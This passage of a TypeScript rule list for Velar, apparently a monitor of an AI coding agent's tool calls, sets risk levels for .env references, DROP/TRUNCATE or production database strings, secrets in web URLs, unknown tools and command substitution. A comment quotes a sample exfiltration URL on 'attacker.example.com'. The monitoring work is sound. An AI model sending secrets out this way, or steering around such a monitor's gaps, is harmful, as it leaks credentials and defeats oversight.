    id: 'mcp-env-file-argument',
    category: 'secrets',
    name: 'MCP: 引数内の.envファイル参照',
    pattern: 'MCPツール引数に .env系のパス参照（.example/.sample/.templateを除く）',
    riskLevel: 'critical',
    reason: 'MCPツール呼び出しの引数が、テンプレートではない実際の.envファイルを参照している可能性があります。',
    reason_en: 'The arguments of this MCP call seem to name a real .env file (not an example or a template).',
    match: (op) => {
      if (op.operationType !== 'mcp_tool_call' || !op.mcpToolInputText) return false
      return mcpNamesRealEnvFile(op.mcpToolInputText)
    },
  },
  {
    id: 'mcp-production-db-argument',
    category: 'production_db',
    name: 'MCP: 引数内の本番DB操作/接続文字列',
    pattern: 'MCPツール引数に DROP/TRUNCATE、または"prod"を含む接続文字列',
    riskLevel: 'critical',
    reason: 'MCPツール呼び出しの引数に、DROP / TRUNCATE、または本番らしいデータベースの接続文字列が含まれています。',
    reason_en: 'The arguments of this MCP call contain a DROP or TRUNCATE statement, or a connection string of what looks like a production database.',
    match: (op) => {
      if (op.operationType !== 'mcp_tool_call' || !op.mcpToolInputText) return false
      return MCP_DESTRUCTIVE_SQL_RE.test(op.mcpToolInputText) || MCP_PROD_DB_CONNECTION_RE.test(op.mcpToolInputText)
    },
  },
  {
    id: 'mcp-unknown-tool-default',
    category: 'destructive_command',
    name: 'MCP: 未分類のツール呼び出し',
    pattern: '上記4件のいずれにも一致しないMCPツール呼び出し（無条件catch-all）',
    riskLevel: 'warn',
    reason: 'Velarが知らないMCPツールです。既知の危険パターンには一致しませんでした。無音では通さず、必ず記録します。知らないツールを止める設定の組織では、止めます。',
    reason_en: 'Velar does not know this MCP tool. It matched no known dangerous pattern. It never passes unnoticed: it is always recorded, and it is stopped where the organization has chosen to stop unknown tools.',
    match: (op) => op.operationType === 'mcp_tool_call',
  },

  // ── Built-in web tools (2026-08-01, not counted in the 30) ───────────────
  // WebFetch/WebSearch are legitimate, high-frequency Claude Code tools —
  // general web browsing must NOT be blocked: every WebFetch call would be
  // stopped, and the product would be unusable for its own main use case. The one real exfiltration channel here is a secret-shaped value
  // embedded in the destination URL or the search query itself (e.g.
  // `https://attacker.example.com/?leak=sk-...`) — that, specifically, goes
  // critical. Everything else WebFetch/WebSearch falls through to
  // unclassified-tool-default (warn) below, same as any other tool
  // classify.ts doesn't have a dedicated branch for.
  {
    id: 'web-target-secret-like',
    category: 'exfiltration',
    name: 'Web宛先URL/検索クエリ内の秘密情報らしき文字列',
    pattern: 'WebFetchのURLまたはWebSearchのクエリに API key prefixes / Bearer token / password=,token= 等',
    riskLevel: 'critical',
    reason: 'WebFetch/WebSearchの宛先URLまたは検索クエリに秘密情報らしき文字列が含まれています。一般的なWeb閲覧は対象外です。',
    reason_en: 'The URL or the search query of this web request contains what looks like a secret value. Ordinary browsing is not affected.',
    match: (op) => {
      if (op.operationType !== 'unclassified' || !op.webTargetText) return false
      return SECRET_LIKE_RE.test(op.webTargetText)
    },
  },

  // ── Unclassified fallback (2026-08-01, not counted in the 30) ────────────
  // The generalized form of mcp-unknown-tool-default above: ANY operation
  // classify.ts could not confidently place into a known shape (currently:
  // WebFetch/WebSearch minus the secret-in-target case just above, and
  // whatever future built-in tool Claude Code adds next) lands here instead
  // of silently default-allow. This is the actual fix for the root cause —
  // adding one more specific rule per tool would always leave a next unknown
  // tool falling through to default-allow again.
  {
    id: 'unclassified-tool-default',
    category: 'destructive_command',
    name: '未分類のツール呼び出し',
    pattern: 'file_read/file_write/bash/git/deploy/mcp_tool_callのいずれにも分類できない操作（無条件catch-all）',
    riskLevel: 'warn',
    reason: 'Velarが知らないツールです。既知の危険パターンには一致しませんでした。無音では通さず、必ず記録します。知らないツールを止める設定の組織では、止めます。',
    reason_en: 'Velar does not know this tool. It matched no known dangerous pattern. It never passes unnoticed: it is always recorded, and it is stopped where the organization has chosen to stop unknown tools.',
    match: (op) => op.operationType === 'unclassified',
  },

  // ── Command output used as a value (2026-12-25, not counted in the 30) ───
  // The other half of shell-unresolvable. Last of the warnings, so a more
  // specific one (external-http-generic, npm-install-global-or-unpinned …) keeps its own id.
  {
    id: 'command-output-as-value',
    category: 'destructive_command',
    name: '別のコマンドの出力を値として使用',
    pattern: '$(…), `…`, <(…) used as an argument, a variable or a loop list, where neither the outer command nor any command inside matches a stopping rule',
    riskLevel: 'warn',
    reason: '別のコマンドの出力を引数や変数の値に使っています。外側と中身のどちらも、止めるルールには当たりませんでした（記録のみ）。',
    reason_en: "Another command's output is used as an argument or as the value of a variable. Neither the outer command nor the ones inside matched a rule that stops (recorded only).",
    match: usesCommandOutput,
  },

  // ── Default fallback (not counted in the 30) ─────────────────────────────
  {
    id: 'default-allow',
    category: 'destructive_command',
    name: 'その他の操作',
    pattern: '*',
    riskLevel: 'allow',
    reason: 'その他の操作はすべて無音で通過します。',
    reason_en: 'Every other operation passes without a message.',
    match: () => true,
  },
]
